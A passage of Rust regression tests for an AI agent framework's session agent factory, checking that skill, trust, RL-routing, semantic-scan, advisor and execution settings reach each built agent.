            shell_ingredients: crate::serve::deps::ShellSessionIngredients::default(),
            capability_scopes_config: zeph_config::CapabilityScopesConfig::default(),
            permission_policy: zeph_tools::PermissionPolicy::default(),
            audit_logger: None,
            policy_gate_pieces: crate::agent_setup::PolicyGatePieces::default(),
            memory: Arc::clone(&memory),
            history_limit: 10,
            recall_limit: 5,
            summarization_threshold: 1000,
            session_config,
            session_persistence_config: zeph_config::SessionConfig::default(),
            resume_condenser: Arc::new(condenser),
            resume_token_counter: Arc::new(token_counter),
            provider_pool: Vec::new(),
            provider_config_snapshot: zeph_core::ProviderConfigSnapshot::default(),
            cost_config: zeph_config::CostConfig::default(),
            cost_ledger: zeph_core::cost::DailyLedger::new(),
            shadow_sentinel_config: zeph_config::ShadowSentinelConfig::default(),
            shadow_sentinel_probe_provider: AnyProvider::Mock(
                zeph_llm::mock::MockProvider::default(),
            ),
            trajectory_sentinel_config: zeph_config::TrajectorySentinelConfig::default(),
            quality_pipeline: None,
            safe_mode: false,
            allowed_paths: vec![],
            tools_enabled: true,
            quarantine_provider: None,
            guardrail_provider: None,
            #[cfg(feature = "classifiers")]
            classifiers_config: zeph_core::config::ClassifiersConfig::default(),
            #[cfg(feature = "classifiers")]
            pii_filter_enabled: false,
            causal_ipi_config: zeph_sanitizer::causal_ipi::CausalIpiConfig::default(),
            causal_provider: None,
            topology_advisor: None,
            nli_config: zeph_sanitizer::nli::NliConfig::default(),
            nli_provider: None,
            secret_registry: None,
            vigil_config: zeph_config::VigilConfig::default(),
            feedback_classifier: None,
            typed_pages_state: None,
            shadow_memory_config: zeph_config::TrajectoryRiskAccumulatorConfig::default(),
            hooks_config: zeph_config::HooksConfig::default(),
            store_routing: zeph_core::config::StoreRoutingConfig::default(),
        };

        let (_, build_agent) =
            Box::pin(build_agent_factory(deps, session_id.clone(), cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let mut agent = build_agent(channel);

        let output = agent
            .handle_skills("confusability")
            .await
            .expect("handle_skills(\"confusability\") must not error");
        assert!(
            output.contains("above 0.42"),
            "skill_confusability_threshold = 0.42 must reach the built Agent's ConfusabilityReport \
             exactly, not the 0.77 disambiguation threshold; got: {output}"
        );
    }

    /// #5867 regression: `build_agent_factory` must call `Agent::with_skill_group_config` so
    /// `ServeAgentDeps::skill_group_structured`/`skill_support_similarity_threshold`/
    /// `skill_min_injection_score` reach the built `Agent` — previously these three fields were
    /// only ever applied on the hot-reload path (`Agent::reload_config`), never at the
    /// `/sessions` cold-start path built here. Mirrors
    /// `build_agent_factory_wires_skill_matching_config` above, using non-default values distinct
    /// from the builder's pre-fix defaults (`false`/`0.50`/`0.20`, matching `SkillState::new()`),
    /// and asserts the exact values echoed by `/skills injection`'s `Display` output, not just
    /// "non-default", so a swapped argument in `with_skill_group_config` would also be caught.
    #[tokio::test]
    #[expect(
        clippy::too_many_lines,
        reason = "build_agent_factory_wires_skill_group_config keeps ordered steps together because they share state and control flow"
    )] // pushed over the limit by the new hooks_config fixture field (#6581)
    async fn build_agent_factory_wires_skill_group_config() {
        use zeph_commands::SkillAccess as _;

        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let session_id = zeph_common::SessionId::new("skill-group-config-test-session");

        let config = zeph_core::config::Config::default();
        let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
        let (condenser, token_counter) = make_test_condenser();

        let skill_meta = zeph_skills::loader::SkillMeta::new(
            zeph_common::SkillName::parse("solo-skill").unwrap(),
            "a lone skill with no confusable sibling",
        );
        let inner_matcher =
            zeph_skills::matcher::SkillMatcher::new(&[&skill_meta], embed_fn_constant)
                .await
                .expect("single-skill matcher construction must succeed with a constant embed_fn");

        let deps = ServeAgentDeps {
            usage_queue: zeph_core::UsageQueue::default(),
            provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            embedding_provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            registry: Arc::new(parking_lot::RwLock::new(
                zeph_skills::registry::SkillRegistry::empty(),
            )),
            matcher: Some(zeph_skills::matcher::SkillMatcherBackend::InMemory(
                inner_matcher,
            )),
            max_active_skills: 5,
            skill_disambiguation_threshold: 0.2,
            skill_two_stage_matching: false,
            skill_confusability_threshold: 0.0,
            // Non-default values for all 3 fields under test: the builder's pre-fix defaults
            // are false / 0.50 / 0.20, matching SkillState::new()'s hardcoded fallback.
            skill_group_structured: true,
            skill_support_similarity_threshold: 0.73,
            skill_min_injection_score: 0.35,
            skill_generation_provider: String::new(),
            skill_disambiguate_provider: String::new(),
            semantic_scan: false,
            semantic_scan_provider: String::new(),
            skill_state_enabled: false,
            interaction: crate::serve::test_support::test_interaction(),
            trust_config: zeph_core::config::TrustConfig::default(),
            rl_routing_enabled: false,
            rl_learning_rate: 0.0,
            rl_weight: 0.0,
            rl_persist_interval: 0,
            rl_warmup_updates: 0,
            rl_head: None,
            tool_executor: Arc::new(zeph_tools::SetCwdExecutor::new(vec![])),
            shell_ingredients: crate::serve::deps::ShellSessionIngredients::default(),
            capability_scopes_config: zeph_config::CapabilityScopesConfig::default(),
            permission_policy: zeph_tools::PermissionPolicy::default(),
            audit_logger: None,
            policy_gate_pieces: crate::agent_setup::PolicyGatePieces::default(),
            memory: Arc::clone(&memory),
            history_limit: 10,
            recall_limit: 5,
            summarization_threshold: 1000,
            session_config,
            session_persistence_config: zeph_config::SessionConfig::default(),
            resume_condenser: Arc::new(condenser),
            resume_token_counter: Arc::new(token_counter),
            provider_pool: Vec::new(),
            provider_config_snapshot: zeph_core::ProviderConfigSnapshot::default(),
            cost_config: zeph_config::CostConfig::default(),
            cost_ledger: zeph_core::cost::DailyLedger::new(),
            shadow_sentinel_config: zeph_config::ShadowSentinelConfig::default(),
            shadow_sentinel_probe_provider: AnyProvider::Mock(
                zeph_llm::mock::MockProvider::default(),
            ),
            trajectory_sentinel_config: zeph_config::TrajectorySentinelConfig::default(),
            quality_pipeline: None,
            safe_mode: false,
            allowed_paths: vec![],
            tools_enabled: true,
            quarantine_provider: None,
            guardrail_provider: None,
            #[cfg(feature = "classifiers")]
            classifiers_config: zeph_core::config::ClassifiersConfig::default(),
            #[cfg(feature = "classifiers")]
            pii_filter_enabled: false,
            causal_ipi_config: zeph_sanitizer::causal_ipi::CausalIpiConfig::default(),
            causal_provider: None,
            topology_advisor: None,
            nli_config: zeph_sanitizer::nli::NliConfig::default(),
            nli_provider: None,
            secret_registry: None,
            vigil_config: zeph_config::VigilConfig::default(),
            feedback_classifier: None,
            typed_pages_state: None,
            shadow_memory_config: zeph_config::TrajectoryRiskAccumulatorConfig::default(),
            hooks_config: zeph_config::HooksConfig::default(),
            store_routing: zeph_core::config::StoreRoutingConfig::default(),
        };

        let (_, build_agent) =
            Box::pin(build_agent_factory(deps, session_id.clone(), cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let mut agent = build_agent(channel);

        let output = agent
            .handle_skills("injection")
            .await
            .expect("handle_skills(\"injection\") must not error");
        assert_eq!(
            output,
            "Skill injection config: group_structured=true, support_similarity_threshold=0.73, \
             min_injection_score=0.35",
            "ServeAgentDeps::skill_group_structured/skill_support_similarity_threshold/\
             skill_min_injection_score must reach the built Agent exactly via \
             with_skill_group_config; got: {output}"
        );
    }

    /// #5920/#5921 regression: `build_agent_factory` must call `Agent::with_trust_config` and
    /// `Agent::with_rl_routing`/`with_rl_head` so `ServeAgentDeps::trust_config`/
    /// `rl_routing_enabled`/`rl_head` reach the built `Agent` — previously these fields did not
    /// exist on `ServeAgentDeps` at all, so every `/sessions`-created agent silently ran skill
    /// trust classification and `SkillOrchestra` RL routing on hardcoded builder defaults
    /// regardless of config. Mirrors `build_agent_factory_wires_skill_group_config` above for
    /// the same wire-X-into-ACP/serve/daemon defect class, applied to trust config and RL
    /// routing this time. Asserts the exact `/skills trust` `Display` output, not just
    /// "non-default", so a swapped argument or a dropped `.with_trust_config(...)`/
    /// `.with_rl_routing(...)` call would also be caught. `rl_head: Some(..)` also exercises
    /// the RL-head wiring path (`deps.rl_head.clone()`, see #5974: the head is now loaded once
    /// in `crate::acp::build_shared_core` rather than per session here).
    #[expect(
        clippy::too_many_lines,
        reason = "exhaustive ServeAgentDeps literal; adding a field pushes it just past the limit"
    )]
    #[tokio::test]
    async fn build_agent_factory_wires_trust_and_rl_config() {
        use zeph_commands::SkillAccess as _;

        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let session_id = zeph_common::SessionId::new("trust-rl-config-test-session");

        let config = zeph_core::config::Config::default();
        let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
        let (condenser, token_counter) = make_test_condenser();

        let trust_config = zeph_core::config::TrustConfig {
            default_level: zeph_common::SkillTrustLevel::Quarantined,
            local_level: zeph_common::SkillTrustLevel::Trusted,
            bundled_level: zeph_common::SkillTrustLevel::Verified,
            hash_mismatch_level: zeph_common::SkillTrustLevel::Blocked,
            ..Default::default()
        };

        let deps = ServeAgentDeps {
            usage_queue: zeph_core::UsageQueue::default(),
            provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            embedding_provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            registry: Arc::new(parking_lot::RwLock::new(
                zeph_skills::registry::SkillRegistry::empty(),
            )),
            matcher: None,
            max_active_skills: 5,
            skill_disambiguation_threshold: 0.2,
            skill_two_stage_matching: false,
            skill_confusability_threshold: 0.0,
            skill_group_structured: false,
            skill_support_similarity_threshold: 0.50,
            skill_min_injection_score: 0.20,
            skill_generation_provider: String::new(),
            skill_disambiguate_provider: String::new(),
            semantic_scan: false,
            semantic_scan_provider: String::new(),
            skill_state_enabled: false,
            interaction: crate::serve::test_support::test_interaction(),
            trust_config,
            rl_routing_enabled: true,
            rl_learning_rate: 0.05,
            rl_weight: 0.3,
            rl_persist_interval: 5,
            rl_warmup_updates: 3,
            rl_head: Some(zeph_skills::rl_head::RoutingHead::new(8)),
            tool_executor: Arc::new(zeph_tools::SetCwdExecutor::new(vec![])),
            shell_ingredients: crate::serve::deps::ShellSessionIngredients::default(),
            capability_scopes_config: zeph_config::CapabilityScopesConfig::default(),
            permission_policy: zeph_tools::PermissionPolicy::default(),
            audit_logger: None,
            policy_gate_pieces: crate::agent_setup::PolicyGatePieces::default(),
            memory: Arc::clone(&memory),
            history_limit: 10,
            recall_limit: 5,
            summarization_threshold: 1000,
            session_config,
            session_persistence_config: zeph_config::SessionConfig::default(),
            resume_condenser: Arc::new(condenser),
            resume_token_counter: Arc::new(token_counter),
            provider_pool: Vec::new(),
            provider_config_snapshot: zeph_core::ProviderConfigSnapshot::default(),
            cost_config: zeph_config::CostConfig::default(),
            cost_ledger: zeph_core::cost::DailyLedger::new(),
            shadow_sentinel_config: zeph_config::ShadowSentinelConfig::default(),
            shadow_sentinel_probe_provider: AnyProvider::Mock(
                zeph_llm::mock::MockProvider::default(),
            ),
            trajectory_sentinel_config: zeph_config::TrajectorySentinelConfig::default(),
            quality_pipeline: None,
            safe_mode: false,
            allowed_paths: vec![],
            tools_enabled: true,
            quarantine_provider: None,
            guardrail_provider: None,
            #[cfg(feature = "classifiers")]
            classifiers_config: zeph_core::config::ClassifiersConfig::default(),
            #[cfg(feature = "classifiers")]
            pii_filter_enabled: false,
            causal_ipi_config: zeph_sanitizer::causal_ipi::CausalIpiConfig::default(),
            causal_provider: None,
            topology_advisor: None,
            nli_config: zeph_sanitizer::nli::NliConfig::default(),
            nli_provider: None,
            secret_registry: None,
            vigil_config: zeph_config::VigilConfig::default(),
            feedback_classifier: None,
            typed_pages_state: None,
            shadow_memory_config: zeph_config::TrajectoryRiskAccumulatorConfig::default(),
            hooks_config: zeph_config::HooksConfig::default(),
            store_routing: zeph_core::config::StoreRoutingConfig::default(),
        };

        let (_, build_agent) =
            Box::pin(build_agent_factory(deps, session_id.clone(), cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let mut agent = build_agent(channel);

        let output = agent
            .handle_skills("trust")
            .await
            .expect("handle_skills(\"trust\") must not error");
        assert_eq!(
            output,
            "Skill trust config: default_level=Quarantined, local_level=Trusted, \
             bundled_level=Verified, hash_mismatch_level=Blocked | RL routing: enabled=true, \
             rl_head_loaded=true",
            "ServeAgentDeps::trust_config/rl_routing_enabled/rl_head must reach the built Agent \
             exactly via with_trust_config/with_rl_routing/with_rl_head; got: {output}"
        );
    }

    /// #5827 regression: `build_agent_factory` must call `Agent::with_semantic_scan` so
    /// `config.skills.semantic_scan`/`semantic_scan_provider` reach the built `Agent` —
    /// previously `ServeAgentDeps` had no such fields and the builder chain never called
    /// `with_semantic_scan`, so every `/sessions`-created agent silently ran Stage-2 skill
    /// semantic-scanning on hardcoded builder defaults (`semantic_scan: false`) regardless of
    /// config.
    ///
    /// `Agent` exposes no `pub` accessor for `semantic_scan`/`semantic_scan_provider` directly,
    /// so this drives the same observable surface the real `/plugins add` command uses
    /// ([`zeph_commands::IntegrationAccess::handle_plugins`]): with an empty `provider_pool`,
    /// `handle_plugins("add <path>")` fails closed on the *unknown provider* branch
    /// (`crates/zeph-core/src/agent/agent_access_impl.rs`) whenever `semantic_scan` is enabled,
    /// and the error message echoes the exact configured provider name — so a dropped or
    /// swapped `with_semantic_scan` argument would also be caught.
    #[tokio::test]
    async fn build_agent_factory_wires_semantic_scan_config() {
        use zeph_commands::IntegrationAccess as _;

        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let session_id = zeph_common::SessionId::new("semantic-scan-config-test-session");

        let config = zeph_core::config::Config::default();
        let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
        let (condenser, token_counter) = make_test_condenser();

        let deps = ServeAgentDeps {
            usage_queue: zeph_core::UsageQueue::default(),
            provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            embedding_provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            registry: Arc::new(parking_lot::RwLock::new(
                zeph_skills::registry::SkillRegistry::empty(),
            )),
            matcher: None,
            max_active_skills: 5,
            skill_disambiguation_threshold: 0.2,
            skill_two_stage_matching: false,
            skill_confusability_threshold: 0.0,
            skill_group_structured: false,
            skill_support_similarity_threshold: 0.50,
            skill_min_injection_score: 0.20,
            skill_generation_provider: String::new(),
            skill_disambiguate_provider: String::new(),
            // Non-default values (pre-fix builder default is `false`/`""`, see
            // `crates/zeph-core/src/agent/state/mod.rs`): proves both fields are wired, not just
            // left on their hardcoded defaults.
            semantic_scan: true,
            semantic_scan_provider: "scan-test-provider".to_owned(),
            skill_state_enabled: false,
            interaction: crate::serve::test_support::test_interaction(),
            trust_config: zeph_core::config::TrustConfig::default(),
            rl_routing_enabled: false,
            rl_learning_rate: 0.0,
            rl_weight: 0.0,
            rl_persist_interval: 0,
            rl_warmup_updates: 0,
            rl_head: None,
            tool_executor: Arc::new(zeph_tools::SetCwdExecutor::new(vec![])),
            shell_ingredients: crate::serve::deps::ShellSessionIngredients::default(),
            capability_scopes_config: zeph_config::CapabilityScopesConfig::default(),
            permission_policy: zeph_tools::PermissionPolicy::default(),
            audit_logger: None,
            policy_gate_pieces: crate::agent_setup::PolicyGatePieces::default(),
            memory: Arc::clone(&memory),
            history_limit: 10,
            recall_limit: 5,
            summarization_threshold: 1000,
            session_config,
            session_persistence_config: zeph_config::SessionConfig::default(),
            resume_condenser: Arc::new(condenser),
            resume_token_counter: Arc::new(token_counter),
            provider_pool: Vec::new(),
            provider_config_snapshot: zeph_core::ProviderConfigSnapshot::default(),
            cost_config: zeph_config::CostConfig::default(),
            cost_ledger: zeph_core::cost::DailyLedger::new(),
            shadow_sentinel_config: zeph_config::ShadowSentinelConfig::default(),
            shadow_sentinel_probe_provider: AnyProvider::Mock(
                zeph_llm::mock::MockProvider::default(),
            ),
            trajectory_sentinel_config: zeph_config::TrajectorySentinelConfig::default(),
            quality_pipeline: None,
            safe_mode: false,
            allowed_paths: vec![],
            tools_enabled: true,
            quarantine_provider: None,
            guardrail_provider: None,
            #[cfg(feature = "classifiers")]
            classifiers_config: zeph_core::config::ClassifiersConfig::default(),
            #[cfg(feature = "classifiers")]
            pii_filter_enabled: false,
            causal_ipi_config: zeph_sanitizer::causal_ipi::CausalIpiConfig::default(),
            causal_provider: None,
            topology_advisor: None,
            nli_config: zeph_sanitizer::nli::NliConfig::default(),
            nli_provider: None,
            secret_registry: None,
            vigil_config: zeph_config::VigilConfig::default(),
            feedback_classifier: None,
            typed_pages_state: None,
            shadow_memory_config: zeph_config::TrajectoryRiskAccumulatorConfig::default(),
            hooks_config: zeph_config::HooksConfig::default(),
            store_routing: zeph_core::config::StoreRoutingConfig::default(),
        };

        let (_, build_agent) =
            Box::pin(build_agent_factory(deps, session_id.clone(), cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let mut agent = build_agent(channel);

        let err = agent
            .handle_plugins("add /nonexistent/plugin/path")
            .await
            .expect_err(
                "handle_plugins(\"add\") must fail closed when semantic_scan is enabled and \
                 semantic_scan_provider is not in the (empty) provider pool",
            );
        let msg = err.to_string();
        assert!(
            msg.contains("semantic_scan_provider") && msg.contains("scan-test-provider"),
            "ServeAgentDeps::semantic_scan/semantic_scan_provider = true/\"scan-test-provider\" \
             must reach the built Agent's fail-closed plugin-add check exactly; got: {msg}"
        );
    }

    /// Builds a minimal [`ServeAgentDeps`] shared by the R3/R4 gate-wiring regression tests
    /// below — `Full` autonomy so [`zeph_tools::TrustGateExecutor`]'s permission-policy
    /// fallback never interferes with the trust/policy assertions under test.
    fn make_gate_test_deps(
        memory: Arc<zeph_memory::semantic::SemanticMemory>,
        session_config: zeph_core::AgentSessionConfig,
        resume_condenser: zeph_session::LlmCondenser,
        resume_token_counter: zeph_agent_context::memory_backend::TokenCounterAdapter,
        policy_gate_pieces: crate::agent_setup::PolicyGatePieces,
    ) -> ServeAgentDeps {
        ServeAgentDeps {
            usage_queue: zeph_core::UsageQueue::default(),
            provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            embedding_provider: AnyProvider::Mock(zeph_llm::mock::MockProvider::default()),
            registry: Arc::new(parking_lot::RwLock::new(
                zeph_skills::registry::SkillRegistry::empty(),
            )),
            matcher: None,
            max_active_skills: 5,
            skill_disambiguation_threshold: 0.2,
            skill_two_stage_matching: false,
            skill_confusability_threshold: 0.0,
            skill_group_structured: false,
            skill_support_similarity_threshold: 0.50,
            skill_min_injection_score: 0.20,
            skill_generation_provider: String::new(),
            skill_disambiguate_provider: String::new(),
            semantic_scan: false,
            semantic_scan_provider: String::new(),
            skill_state_enabled: false,
            interaction: crate::serve::test_support::test_interaction(),
            trust_config: zeph_core::config::TrustConfig::default(),
            rl_routing_enabled: false,
            rl_learning_rate: 0.0,
            rl_weight: 0.0,
            rl_persist_interval: 0,
            rl_warmup_updates: 0,
            rl_head: None,
            tool_executor: Arc::new(zeph_tools::SetCwdExecutor::new(vec![])),
            shell_ingredients: crate::serve::deps::ShellSessionIngredients::default(),
            capability_scopes_config: zeph_config::CapabilityScopesConfig::default(),
            permission_policy: zeph_tools::PermissionPolicy::default()
                .with_autonomy(zeph_tools::AutonomyLevel::Full),
            audit_logger: None,
            policy_gate_pieces,
            memory,
            history_limit: 10,
            recall_limit: 5,
            summarization_threshold: 1000,
            session_config,
            session_persistence_config: zeph_config::SessionConfig::default(),
            resume_condenser: Arc::new(resume_condenser),
            resume_token_counter: Arc::new(resume_token_counter),
            provider_pool: Vec::new(),
            provider_config_snapshot: zeph_core::ProviderConfigSnapshot::default(),
            cost_config: zeph_config::CostConfig::default(),
            cost_ledger: zeph_core::cost::DailyLedger::new(),
            shadow_sentinel_config: zeph_config::ShadowSentinelConfig::default(),
            shadow_sentinel_probe_provider: AnyProvider::Mock(
                zeph_llm::mock::MockProvider::default(),
            ),
            trajectory_sentinel_config: zeph_config::TrajectorySentinelConfig::default(),
            quality_pipeline: None,
            safe_mode: false,
            allowed_paths: vec![],
            tools_enabled: true,
            quarantine_provider: None,
            guardrail_provider: None,
            #[cfg(feature = "classifiers")]
            classifiers_config: zeph_core::config::ClassifiersConfig::default(),
            #[cfg(feature = "classifiers")]
            pii_filter_enabled: false,
            causal_ipi_config: zeph_sanitizer::causal_ipi::CausalIpiConfig::default(),
            causal_provider: None,
            topology_advisor: None,
            nli_config: zeph_sanitizer::nli::NliConfig::default(),
            nli_provider: None,
            secret_registry: None,
            vigil_config: zeph_config::VigilConfig::default(),
            feedback_classifier: None,
            typed_pages_state: None,
            shadow_memory_config: zeph_config::TrajectoryRiskAccumulatorConfig::default(),
            hooks_config: zeph_config::HooksConfig::default(),
            store_routing: zeph_core::config::StoreRoutingConfig::default(),
        }
    }

    /// #7328: the advisor in `ServeAgentDeps` reaches the session agent, whose shutdown writes
    /// the advisor state.
    #[tokio::test]
    async fn build_agent_factory_wires_the_topology_advisor() {
        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let dir = tempfile::tempdir().unwrap();
        let state_path = dir.path().join("adaptorch.json");
        let session_config =
            zeph_core::AgentSessionConfig::from_config(&zeph_core::config::Config::default(), 4096);
        let (condenser, token_counter) = make_test_condenser();
        let mut deps = make_gate_test_deps(
            Arc::clone(&memory),
            session_config,
            condenser,
            token_counter,
            crate::agent_setup::PolicyGatePieces::default(),
        );
        deps.topology_advisor = Some(Arc::new(zeph_orchestration::TopologyAdvisor::new(
            Arc::new(AnyProvider::Mock(zeph_llm::mock::MockProvider::default())),
            state_path.clone(),
            std::time::Duration::from_secs(1),
        )));

        let session_id = zeph_common::SessionId::new("advisor-session");
        let (_, build_agent) = Box::pin(build_agent_factory(deps, session_id, cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let mut agent = build_agent(channel);
        agent.shutdown().await;

        assert!(state_path.exists());
    }

    fn make_tool_call(tool_id: &str) -> zeph_tools::ToolCall {
        zeph_tools::ToolCall {
            tool_id: tool_id.into(),
            params: serde_json::Map::new(),
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        }
    }

    /// Stack size for [`build_agent_factory_gates_trust_state_independently_per_session`]'s
    /// dedicated test thread. Matches the `coverage` job's `RUST_MIN_STACK` in
    /// `.github/workflows/ci.yml` (set for this same test under `-C instrument-coverage`,
    /// commit `9a1efb89a`) — `Builder::stack_size` takes precedence over `RUST_MIN_STACK`, so
    /// this must stay at least as large or it would silently shrink that protection back down.
    const TEST_THREAD_STACK_SIZE: usize = 32 * 1024 * 1024;

    /// Runs an async test body on its own thread with [`TEST_THREAD_STACK_SIZE`].
    fn run_on_large_stack<F>(name: &str, body: impl FnOnce() -> F + Send + 'static)
    where
        F: std::future::Future<Output = ()>,
    {
        let result = std::thread::Builder::new()
            .name(name.to_owned())
            .stack_size(TEST_THREAD_STACK_SIZE)
            .spawn(|| {
                tokio::runtime::Builder::new_current_thread()
                    .enable_all()
                    .build()
                    .expect("failed to build test runtime")
                    .block_on(body());
            })
            .expect("failed to spawn test thread")
            .join();
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// R3 (SEC-H1 guardrail, #5973/#5977): `build_agent_factory` must give each session its
    /// OWN `TrustGateExecutor` trust-state instance — not share one gated executor (and its
    /// single mutable `effective_trust` atomic) across every `/sessions` agent built from the
    /// same `ServeAgentDeps`. Builds ONE `ServeAgentDeps`, spawns TWO agents from it, sets
    /// session A's trust to `Quarantined` then session B's to `Trusted` (the order that would
    /// fail under eager/shared gating: B's write would clobber a shared atomic written after
    /// A's), and asserts A's `bash` (`QUARANTINE_DENIED`) call is STILL Blocked. This test FAILS
    /// if `ServeAgentDeps::tool_executor`/`build_agent_factory` reverts to gating once, eagerly,
    /// in `assemble_serve_deps` instead of per session.
    ///
    /// Runs the test body on a dedicated large-stack thread instead of directly under
    /// `#[tokio::test]`. This test keeps TWO full `Agent`s alive simultaneously plus a large
    /// `Config` (see #6699): in an unoptimized build, the self-by-value setter chain in
    /// `agent_setup.rs`/`agent_factory.rs` (~120 calls) that constructs each `Agent<C>`, combined
    /// with `--features full`'s unboxed `AnyProvider` variants (`Candle`/`Gonka`/`Cocoon`),
    /// consumes most of the default 2 MiB test-thread stack before a downstream `regex_automata`
    /// SIMD prefilter build (`VigilGate::try_new`) is reached, overflowing it. Same pattern as
    /// `MAIN_THREAD_STACK_SIZE` in `src/main.rs` (#5394) — a large/deep-frame condition, not
    /// unbounded recursion.
    #[test]
    fn build_agent_factory_gates_trust_state_independently_per_session() {
        run_on_large_stack(
            "agent-factory-trust-state-test",
            build_agent_factory_gates_trust_state_independently_per_session_body,
        );
    }

    /// #7483: every `serve-sessions` session's shell applies `[execution] default_env`.
    #[test]
    fn build_agent_factory_applies_the_default_execution_environment() {
        run_on_large_stack(
            "agent-factory-execution-env-test",
            build_agent_factory_applies_the_default_execution_environment_body,
        );
    }

    async fn build_agent_factory_applies_the_default_execution_environment_body() {
        use crate::agent_setup::execution_fixture as fixture;

        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let mut config = zeph_core::config::Config::default();
        let _dir = fixture::set_default_environment(&mut config);
        let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
        let (condenser, token_counter) = make_test_condenser();
        let mut deps = make_gate_test_deps(
            Arc::clone(&memory),
            session_config,
            condenser,
            token_counter,
            crate::agent_setup::PolicyGatePieces::default(),
        );
        deps.shell_ingredients.config = config.tools.shell.clone();
        deps.shell_ingredients.execution = config.execution.clone();
        deps.permission_policy =
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full);

        let session_id = zeph_common::SessionId::new("execution-env-session");
        let (_, build_agent) = Box::pin(build_agent_factory(deps, session_id, cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let agent = build_agent(channel);

        fixture::assert_ran_in_default_environment(
            agent
                .tool_executor_arc()
                .execute_tool_call_erased(&fixture::probe_call())
                .await,
        );
    }

    /// Spec 090/091 wiring: `ServeAgentDeps::interaction` must reach each session's `Agent`.
    /// Large-stack thread for the same reason as the trust-state test above (#6699).
    #[test]
    fn build_agent_factory_wires_interaction_config() {
        run_on_large_stack(
            "agent-factory-interaction-test",
            build_agent_factory_wires_interaction_config_body,
        );
    }

    /// #7146: two agents built for the SAME session id on one shared supervisor (a serve session
    /// restarted while the old actor drains) must register distinct scoped task names, or the
    /// second spawn replaces the first agent's `cancel_bridge` entry (#7136).
    #[test]
    fn build_agent_factory_scopes_task_names_per_agent_instance() {
        run_on_large_stack(
            "agent-factory-task-scope-test",
            build_agent_factory_scopes_task_names_per_agent_instance_body,
        );
    }

    async fn build_agent_factory_scopes_task_names_per_agent_instance_body() {
        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let session_id = zeph_common::SessionId::new("shared-session");
        let supervisor = zeph_common::task_supervisor::TaskSupervisor::new(
            tokio_util::sync::CancellationToken::new(),
        );

        let mut live_agents = Vec::new();
        for _ in 0..2 {
            let config = zeph_core::config::Config::default();
            let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
            let (condenser, token_counter) = make_test_condenser();
            let mut deps = make_gate_test_deps(
                Arc::clone(&memory),
                session_config,
                condenser,
                token_counter,
                crate::agent_setup::PolicyGatePieces::default(),
            );
            deps.shell_ingredients.task_supervisor = supervisor.clone();

            let (_, build_agent) =
                Box::pin(build_agent_factory(deps, session_id.clone(), cid, false)).await;
            let (channel, handle) = zeph_core::LoopbackChannel::pair(64);
            let mut agent = build_agent(channel);
            handle
                .input_tx
                .send(zeph_core::channel::ChannelMessage {
                    text: "hello".to_owned(),
                    attachments: vec![],
                    is_guest_context: false,
                    is_from_bot: false,
                    owner_key: None,
                })
                .await
                .unwrap();
            let zeph_core::LoopbackHandle {
                input_tx,
                output_rx,
                cancel_signal,
            } = handle;
            drop(input_tx);
            agent.run().await.unwrap();
            live_agents.push((agent, output_rx, cancel_signal));
        }

        let bridges: Vec<String> = supervisor
            .snapshot()
            .iter()
            .filter(|t| t.name.contains("cancel_bridge"))
            .map(|t| t.name.to_string())
            .collect();
        assert_eq!(
            bridges.len(),
            2,
            "both live agents keep a bridge: {bridges:?}"
        );
        assert_ne!(bridges[0], bridges[1]);
        for name in &bridges {
            assert!(
                name.contains(".shared-session."),
                "scoped name must embed the session id: {name}"
            );
        }
    }

    async fn build_agent_factory_wires_interaction_config_body() {
        let memory = make_memory().await;
        let cid = memory.sqlite().create_conversation().await.unwrap();
        let session_id = zeph_common::SessionId::new("interaction-session");

        let mut config = zeph_core::config::Config::default();
        config.tools.ask_user.enabled = true;
        config.llm.cache_keepalive.enabled = true;
        let session_config = zeph_core::AgentSessionConfig::from_config(&config, 4096);
        let (condenser, token_counter) = make_test_condenser();
        let mut deps = make_gate_test_deps(
            Arc::clone(&memory),
            session_config,
            condenser,
            token_counter,
            crate::agent_setup::PolicyGatePieces::default(),
        );
        deps.interaction = zeph_core::InteractionConfig::from_config(&config);

        let (_, build_agent) = Box::pin(build_agent_factory(deps, session_id, cid, false)).await;
        let (channel, _handle) = zeph_core::LoopbackChannel::pair(8);
        let agent = build_agent(channel);
        assert_eq!(
            agent.interaction_config(),
            zeph_core::InteractionConfig::from_config(&config)
        );
        assert!(agent.interaction_config().ask_user.enabled);
        assert!(agent.interaction_config().cache_keepalive.enabled);
    }

    async fn build_agent_factory_gates_trust_state_independently_per_session_body() {
        let memory = make_memory().await;
        let cid_a = memory.sqlite().create_conversation().await.unwrap();
        let cid_b = memory.sqlite().create_conversation().await.unwrap();
        let session_id_a = zeph_common::SessionId::new("trust-race-session-a");
        let session_id_b = zeph_common::SessionId::new("trust-race-session-b");

